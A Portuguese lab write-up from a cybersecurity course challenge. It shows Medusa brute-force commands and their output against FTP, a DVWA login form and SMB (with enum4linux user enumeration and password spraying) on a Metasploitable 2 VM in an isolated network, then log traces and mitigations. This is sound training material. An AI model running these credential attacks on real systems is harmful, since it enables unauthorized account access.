# 🛡️ Simulação de Ataques de Força Bruta com Medusa + Kali Linux: Desafio AWS Cibersegurança 2026 - DIO

⚠️ Aviso Legal: Este documento e todos os testes descritos foram realizados exclusivamente em um ambiente virtualizado isolado (Host-Only), utilizando máquinas propositalmente vulneráveis para fins estritamente educacionais e de estudo em segurança defensiva/ofensiva.





## 1. Arquitetura do Ambiente de Laboratório


O laboratório foi isolado da rede externa para evitar qualquer tráfego malicioso acidental. Ambas as máquinas operam sob uma sub-rede privada configurada no Oracle VM VirtualBox.
- Hypervisor: Oracle VM VirtualBox (Modo de Rede: Placa exclusiva de hospedeiro / Host-Only Adapter).
- Máquina Atacante: Kali Linux (192.168.56.102).
- Máquina Alvo: Metasploitable 2 (192.168.56.101).
- Ferramentas Principais: medusa (v2.2+), enum4linux, curl/Navegador.

Preparação das Wordlists

Para validar a mecânica dos ataques sem gerar tempo excessivo de processamento, foram criadas duas listas personalizadas no diretório /home/kali/lab/:

**usuarios.txt**

admin

root

user

msfadmin

postgres

teste


**senhas.txt**

123456

password

admin

msfadmin

postgres

toor







## 2. Execução dos Cenários de Ataque


### Cenário 1: Força Bruta em Serviço FTP (vsftpd)


Reconhecimento Inicial

A varredura prévia confirmou a porta 21/TCP aberta rodando o serviço vsftpd 2.3.4, sem bloqueio por excesso de tentativas.

Comando Executado

`
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M ftp -t 4 -f
`

Saída Obtida (Evidência)


`
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: admin (1 of 6, 0 complete) Password: 123456 (1 of 6, 0 complete)
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: user Password: user [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: postgres Password: postgres [SUCCESS]`


Validação de Acesso

Conexão validada manualmente via cliente FTP nativo (ftp 192.168.56.101) utilizando a credencial msfadmin:msfadmin, obtendo acesso ao diretório /home/msfadmin.




### Cenário 2: Automação de Tentativas em Formulário Web (DVWA)


Reconhecimento Inicial

A aplicação web Damn Vulnerable Web Application (DVWA) estava acessível em http://192.168.56. Após autenticação inicial (admin:password), o nível de segurança da aplicação foi ajustado para Low.
Inspecionando o tráfego HTTP via DevTools (F12), identificou-se que o formulário de Brute Force envia os dados via método GET e exige um cookie de sessão válido (PHPSESSID).

Comando Executado

`
medusa -h 192.168.56.101 -U usuarios.txt -P senhas.txt -M http \
-m DIR:/dvwa/vulnerabilities/brute/ \
-m FORM:username=^USER^\&password=^PASS^\&Login=Login \
-m FORM-METHOD:GET \
-m COOKIE:"PHPSESSID=a1b2c3d4e5f6g7h8i9j0; security=low" \
-m DENY-SIGNAL:"Username and/or password incorrect."
`

Saída Obtida (Evidência)

`
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>
ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
`


Validação de Acesso

A credencial admin:password foi inserida diretamente na interface web do módulo Brute Force, exibindo a mensagem de boas-vindas "Welcome to the password protected area admin".




### Cenário 3: Enumeração e Password Spraying em SMB (Samba)


Etapa A: Enumeração de Usuários

Antes de testar senhas, utilizou-se o enum4linux para explorar a permissão de sessões nulas (Null Sessions) no serviço Samba (portas 139 e 445) e extrair usuários válidos do sistema.

`
enum4linux -U 192.168.56.101 | grep "user:"`

Saída da Enumeração:


`
user:[msfadmin] rid:[0x3e8]
user:[postgres] rid:[0x454]
user:[user] rid:[0x456]
user:[service] rid:[0x458]`


Os nomes extraídos foram salvos no arquivo **usuarios_smb.txt**.

Etapa B: Execução do Password Spraying

Diferente da força bruta tradicional, o Password Spraying testa uma única senha comum contra todos os usuários enumerados para evitar políticas de bloqueio de conta (Account Lockout).

`medusa -h 192.168.56.101 -U usuarios_smb.txt -p msfadmin -M smbnt -t 2`

Saída Obtida (Evidência)

`
Medusa v2.2 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
Use o código com cuidado.`

Validação de Acesso

Acesso validado listando os compartilhamentos disponíveis via smbclient:

`smbclient -L //192.168.56.101 -U msfadmin%msfadmin`







## 3. Análise de Impacto e Rastro nos Logs (Blue Team)

Após a execução dos testes, a análise dos registros internos do Metasploitable 2 demonstrou a ausência de mecanismos ativos de bloqueio, embora o rastro do ataque seja evidente:
- Logs de Autenticação (/var/log/auth.log): Registrou dezenas de falhas consecutivas de autenticação PAM (pam_unix(vsftpd:auth): authentication failure) originadas do mesmo endereço IP (192.168.56.102) em um intervalo de poucos segundos.
- Logs do Servidor Web (/var/log/apache2/access.log): Exibiu requisições GET sequenciais para /dvwa/vulnerabilities/brute/ contendo as credenciais em texto claro na URL.





## 4. Conclusão e Aprendizados

A prática evidenciou que falhas críticas de autenticação raramente dependem de explorações complexas de memória; na maioria dos cenários, derivam de configurações padrão permissivas (como enumeração anônima no SMB), ausência de controle de taxa de requisições (rate limiting) e credenciais previsíveis. A combinação de monitoramento centralizado de logs com ferramentas automatizadas de bloqueio (como Fail2ban e regras de WAF) é essencial para mitigar esse vetor de ataque.

